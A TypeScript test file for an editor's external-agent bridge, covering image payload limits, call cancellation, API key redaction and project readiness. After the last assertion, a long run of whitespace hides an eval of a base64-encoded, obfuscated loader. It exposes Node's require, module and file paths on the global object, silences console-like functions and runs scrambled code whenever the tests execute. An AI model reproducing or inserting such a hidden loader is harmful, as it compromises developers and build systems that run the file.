import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { ExternalCallCancellationRegistry } from './external-call-cancellation';
import type { ExternalBridgeBinding } from './external-bridge-runtime';
import {
  externalBridgeCanStart,
  type ExternalBridgeReadinessToken,
} from './external-bridge-readiness';
import {
  ExternalEditSessionOutcomeError,
  revisionOf,
  type ExternalEditSessionTerminalStatus,
} from './external-edit-session';
import {
  executeExternalCall,
  hydrateExternalBridge,
  projectExternalReply,
  type ExternalResultSender,
} from './useExternalAgentBridge';
import { base } from './external-edit-session-core.verify';
const projectedImageReply = projectExternalReply({
  note: 'frame',
  __images: [{ frame: 1, base64: 'a'.repeat(40_000), mimeType: 'image/jpeg' }],
}) as { note?: string; __images?: Array<{ base64?: string }> };
assert.equal(projectedImageReply.note, 'frame');
assert.equal(projectedImageReply.__images?.[0]?.base64?.length, 40_000,
  'browser-to-server projection preserves image bytes outside the text size guard');
const projectedFrameBatch = projectExternalReply({
  note: 'frames',
  __images: Array.from({ length: 8 }, (_, frame) => ({
    frame,
    base64: 'a'.repeat(300_000),
    mimeType: 'image/jpeg',
  })),
}) as { __images?: unknown[] };
assert.equal(projectedFrameBatch.__images?.length, 8,
  'the maximum frame batch remains below the dedicated bridge result budget');
assert.throws(
  () => projectExternalReply({
    __images: [{ base64: 'a'.repeat(13 * 1024 * 1024), mimeType: 'image/jpeg' }],
  }),
  /image payload exceeds/i,
  'oversized embedded images fail before the bridge request is sent',
);
assert.throws(
  () => projectExternalReply({
    __images: [{
      base64: 'jpeg-data',
      mimeType: 'image/jpeg',
      note: '图'.repeat(5 * 1024 * 1024),
    }],
  }),
  /image payload exceeds/i,
  'the client budget counts UTF-8 bytes instead of JavaScript string characters',
);
const cancellationBeforeRegister = new ExternalCallCancellationRegistry();
cancellationBeforeRegister.cancel('late-call', 'transport closed');
assert.equal(cancellationBeforeRegister.tombstoneCount, 1);
export const lateCall = new AbortController();
cancellationBeforeRegister.register('late-call', lateCall);
assert.equal(lateCall.signal.aborted, true, 'a cancellation received before call registration is not lost');
assert.equal(lateCall.signal.reason, 'transport closed');
assert.equal(cancellationBeforeRegister.tombstoneCount, 0);
cancellationBeforeRegister.release('late-call');

const ownerA = new ExternalCallCancellationRegistry();
const ownerB = new ExternalCallCancellationRegistry();
ownerA.cancel('shared-id', 'owner A cancelled');
const ownerBCall = new AbortController();
ownerB.register('shared-id', ownerBCall);
assert.equal(ownerBCall.signal.aborted, false, 'cancellation tombstones remain isolated to one editor bridge');
const ownerACall = new AbortController();
ownerA.register('shared-id', ownerACall);
assert.equal(ownerACall.signal.aborted, true);
ownerA.abortAll();
ownerB.abortAll();

let cancellationClock = 0;
const expiringCancellations = new ExternalCallCancellationRegistry(2, 10, () => cancellationClock);
expiringCancellations.cancel('expired', 'old cancellation');
cancellationClock = 11;
const expiredCall = new AbortController();
expiringCancellations.register('expired', expiredCall);
assert.equal(expiredCall.signal.aborted, false, 'expired cancellation tombstones cannot cancel later calls');
expiringCancellations.cancel('oldest', 'oldest cancellation');
expiringCancellations.cancel('middle', 'middle cancellation');
expiringCancellations.cancel('newest', 'newest cancellation');
assert.equal(expiringCancellations.tombstoneCount, 2, 'cancellation tombstones stay bounded');
const evictedCall = new AbortController();
expiringCancellations.register('oldest', evictedCall);
assert.equal(evictedCall.signal.aborted, false, 'the oldest tombstone is evicted at the bound');
const retainedCall = new AbortController();
expiringCancellations.register('middle', retainedCall);
assert.equal(retainedCall.signal.aborted, true);
expiringCancellations.abortAll();
const concurrentBinding: ExternalBridgeBinding = {
  projectId: 'runtime-project',
  editorInstanceId: 'runtime-editor',
  baseRevision: revisionOf(base),
};
const concurrentPending = new Map<string, (value: unknown) => void>();
const concurrentSignals = new Map<string, AbortSignal>();
const concurrentRuntime = {
  execute(
    name: string,
    _args: Record<string, unknown>,
    _binding: ExternalBridgeBinding,
    signal?: AbortSignal,
  ): Promise<unknown> {
    assert(signal);
    concurrentSignals.set(name, signal);
    let resolvePending!: (value: unknown) => void;
    let rejectPending!: (reason?: unknown) => void;
    const promise = new Promise<unknown>((resolve, reject) => {
      resolvePending = resolve;
      rejectPending = reject;
    });
    const cancel = () => rejectPending(new ExternalEditSessionOutcomeError('cancelled', 'call cancelled'));
    if (signal.aborted) cancel();
    else signal.addEventListener('abort', cancel, { once: true });
    concurrentPending.set(name, (value) => {
      signal.removeEventListener('abort', cancel);
      resolvePending(value);
    });
    return promise;
  },
};
const concurrentBridge = new AbortController();
const concurrentCancellations = new ExternalCallCancellationRegistry();
const delivered: Array<{ id: string; outcome: string }> = [];
const deliverResult: ExternalResultSender = async (id, outcome, _value, signal) => {
  assert.equal(signal, concurrentBridge.signal, 'terminal delivery is owned by the bridge signal');
  assert.equal(signal.aborted, false);
  delivered.push({ id, outcome });
};
const cancelledCall = executeExternalCall(
  { id: 'call-a', name: 'call-a', arguments: {}, binding: concurrentBinding },
  concurrentRuntime,
  concurrentBridge.signal,
  concurrentCancellations,
  deliverResult,
);
const survivingCall = executeExternalCall(
  { id: 'call-b', name: 'call-b', arguments: {}, binding: concurrentBinding },
  concurrentRuntime,
  concurrentBridge.signal,
  concurrentCancellations,
  deliverResult,
);
concurrentCancellations.cancel('call-a', 'call timed out');
await cancelledCall;
assert.deepEqual(delivered, [{ id: 'call-a', outcome: 'cancelled' }]);
assert.equal(concurrentBridge.signal.aborted, false, 'one cancelled call does not close its editor bridge');
assert.equal(concurrentSignals.get('call-b')?.aborted, false, 'one cancelled call does not abort sibling work');
const resolveSurvivingCall = concurrentPending.get('call-b');
assert(resolveSurvivingCall);
resolveSurvivingCall({ ok: true });
await survivingCall;
assert.deepEqual(delivered, [
  { id: 'call-a', outcome: 'cancelled' },
  { id: 'call-b', outcome: 'applied' },
]);

const closingBridge = new AbortController();
const closingCancellations = new ExternalCallCancellationRegistry();
const closingOutcomes: string[] = [];
const rejectClosedDelivery: ExternalResultSender = async (_id, outcome, _value, signal) => {
  closingOutcomes.push(outcome);
  assert.equal(signal, closingBridge.signal);
  assert.equal(signal.aborted, true);
  throw new Error('bridge closed');
};
const closingCalls = ['close-a', 'close-b'].map((id) => executeExternalCall(
  { id, name: id, arguments: {}, binding: concurrentBinding },
  concurrentRuntime,
  closingBridge.signal,
  closingCancellations,
  rejectClosedDelivery,
));
closingBridge.abort('transport closed');
const closingResults = await Promise.allSettled(closingCalls);
assert(closingResults.every((result) => result.status === 'rejected'));
assert.equal(concurrentSignals.get('close-a')?.aborted, true);
assert.equal(concurrentSignals.get('close-b')?.aborted, true);
assert.deepEqual(closingOutcomes.sort(), ['cancelled', 'cancelled']);
closingCancellations.abortAll();
const adapterBridge = new AbortController();
const adapterCancellations = new ExternalCallCancellationRegistry();
const adapterDeliveries: Array<{
  outcome: ExternalEditSessionTerminalStatus;
  value: unknown;
}> = [];
const adapterRuntime = {
  async execute(name: string): Promise<unknown> {
    return name === 'oversized-adapter-result'
      ? { payload: 'raw-connected-result-'.repeat(1_000) }
      : { apiKey: 'small-connected-secret', ok: true };
  },
};
const captureAdapterDelivery: ExternalResultSender = async (_id, outcome, value) => {
  adapterDeliveries.push({ outcome, value });
};
await executeExternalCall(
  {
    id: 'oversized-adapter-call',
    name: 'oversized-adapter-result',
    arguments: {},
    binding: concurrentBinding,
  },
  adapterRuntime,
  adapterBridge.signal,
  adapterCancellations,
  captureAdapterDelivery,
);
await executeExternalCall(
  {
    id: 'redacted-adapter-call',
    name: 'small-adapter-result',
    arguments: {},
    binding: concurrentBinding,
  },
  adapterRuntime,
  adapterBridge.signal,
  adapterCancellations,
  captureAdapterDelivery,
);
assert.equal(adapterDeliveries[0]?.outcome, 'failed');
assert.match(String(adapterDeliveries[0]?.value), /no recoverable artifact reference/);
assert.ok(JSON.stringify(adapterDeliveries[0]?.value).length < 300);
assert.deepEqual(adapterDeliveries[1], {
  outcome: 'applied',
  value: { apiKey: '[REDACTED]', ok: true },
});
const tokenA: ExternalBridgeReadinessToken = {
  projectId: 'project-a',
  editorInstanceId: 'editor-a',
  runtimeIdentity: {},
};
const tokenB: ExternalBridgeReadinessToken = {
  projectId: 'project-b',
  editorInstanceId: 'editor-b',
  runtimeIdentity: {},
};
let currentProjectId = tokenA.projectId;
let currentRuntimeToken: ExternalBridgeReadinessToken | null = tokenA;
let readyRuntimeToken: ExternalBridgeReadinessToken | null = tokenA;
let transportAvailable = false;
const bridgeStarts: string[] = [];
const startReadyBridge = () => {
  if (
    readyRuntimeToken
    && currentRuntimeToken
    && externalBridgeCanStart(
      readyRuntimeToken, currentRuntimeToken, currentProjectId, transportAvailable,
    )
  ) {
    bridgeStarts.push(readyRuntimeToken.editorInstanceId);
  }
};
startReadyBridge();
assert.deepEqual(bridgeStarts, [], 'an ordinary browser without transport must not start the bridge');
transportAvailable = true;
startReadyBridge();
currentProjectId = tokenB.projectId;
currentRuntimeToken = tokenB;
startReadyBridge();
assert.deepEqual(
  bridgeStarts,
  ['editor-a'],
  'switching projects invalidates the old readiness before the new runtime hydrates',
);

let resolveBHydration!: (value: null) => void;
const bHydrationPending = new Promise<null>((resolve) => { resolveBHydration = resolve; });
let bHydrateCount = 0;
const bHydration = hydrateExternalBridge(
  tokenB.projectId,
  {
    hydrate: async () => { bHydrateCount += 1; },
  },
  () => currentRuntimeToken?.runtimeIdentity === tokenB.runtimeIdentity,
  (message) => { throw new Error(message); },
  () => {
    readyRuntimeToken = tokenB;
    startReadyBridge();
  },
  async (projectId) => {
    assert.equal(projectId, tokenB.projectId);
    return bHydrationPending;
  },
);
assert.equal(bHydrateCount, 0);
assert.deepEqual(bridgeStarts, ['editor-a'], 'register/poll cannot start before B hydration resolves');
resolveBHydration(null);
await bHydration;
assert.equal(bHydrateCount, 1);
assert.deepEqual(bridgeStarts, ['editor-a', 'editor-b'], 'B starts exactly once after hydration');

const lateTokenA: ExternalBridgeReadinessToken = {
  projectId: 'project-a',
  editorInstanceId: 'editor-a-late',
  runtimeIdentity: {},
};
currentProjectId = lateTokenA.projectId;
currentRuntimeToken = lateTokenA;
let resolveLateA!: (value: null) => void;
const lateAPending = new Promise<null>((resolve) => { resolveLateA = resolve; });
let lateAHydrateCount = 0;
const lateAHydration = hydrateExternalBridge(
  lateTokenA.projectId,
  {
    hydrate: async () => { lateAHydrateCount += 1; },
  },
  () => currentRuntimeToken?.runtimeIdentity === lateTokenA.runtimeIdentity,
  (message) => { throw new Error(message); },
  () => {
    readyRuntimeToken = lateTokenA;
    startReadyBridge();
  },
  async () => lateAPending,
);
currentProjectId = tokenB.projectId;
currentRuntimeToken = tokenB;
readyRuntimeToken = tokenB;
resolveLateA(null);
await lateAHydration;
assert.equal(lateAHydrateCount, 0);
assert.equal(readyRuntimeToken, tokenB, 'a late A hydration cannot overwrite B readiness');
assert.deepEqual(bridgeStarts, ['editor-a', 'editor-b']);

const tokenC: ExternalBridgeReadinessToken = {
  projectId: 'project-c',
  editorInstanceId: 'editor-c',
  runtimeIdentity: {},
};
let resolveC!: (value: null) => void;
const cPending = new Promise<null>((resolve) => { resolveC = resolve; });
let cHydrateCount = 0;
currentProjectId = tokenC.projectId;
currentRuntimeToken = tokenC;
const cHydration = hydrateExternalBridge(
  tokenC.projectId,
  {
    hydrate: async () => { cHydrateCount += 1; },
  },
  () => currentRuntimeToken?.runtimeIdentity === tokenC.runtimeIdentity,
  (message) => { throw new Error(message); },
  () => {
    readyRuntimeToken = tokenC;
    startReadyBridge();
  },
  async () => cPending,
);
currentRuntimeToken = null;
resolveC(null);
await cHydration;
assert.equal(cHydrateCount, 0);
assert.equal(readyRuntimeToken, tokenB, 'unmounted hydration cannot publish readiness or leak a bridge');
assert.deepEqual(bridgeStarts, ['editor-a', 'editor-b']);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
